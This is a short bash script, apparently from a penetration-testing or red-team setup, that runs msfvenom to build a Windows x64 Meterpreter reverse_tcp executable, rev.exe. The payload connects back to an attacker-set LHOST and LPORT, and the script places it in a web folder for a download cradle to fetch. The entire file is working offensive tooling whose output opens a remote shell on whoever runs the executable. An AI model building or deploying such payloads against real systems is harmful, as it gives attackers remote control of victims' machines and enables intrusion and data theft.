#!/usr/bin/env bash
# build-payload.sh — build the meterpreter exe the cradle will fetch.
# Usage: LHOST=192.168.56.10 LPORT=4444 ./build-payload.sh
# Output: ./www/rev.exe

set -euo pipefail
: "${LHOST:?set LHOST}"
: "${LPORT:?set LPORT}"

mkdir -p ./www

msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST="$LHOST" LPORT="$LPORT" \
  -f exe -o ./www/rev.exe

echo "[+] built ./www/rev.exe -> ${LHOST}:${LPORT}"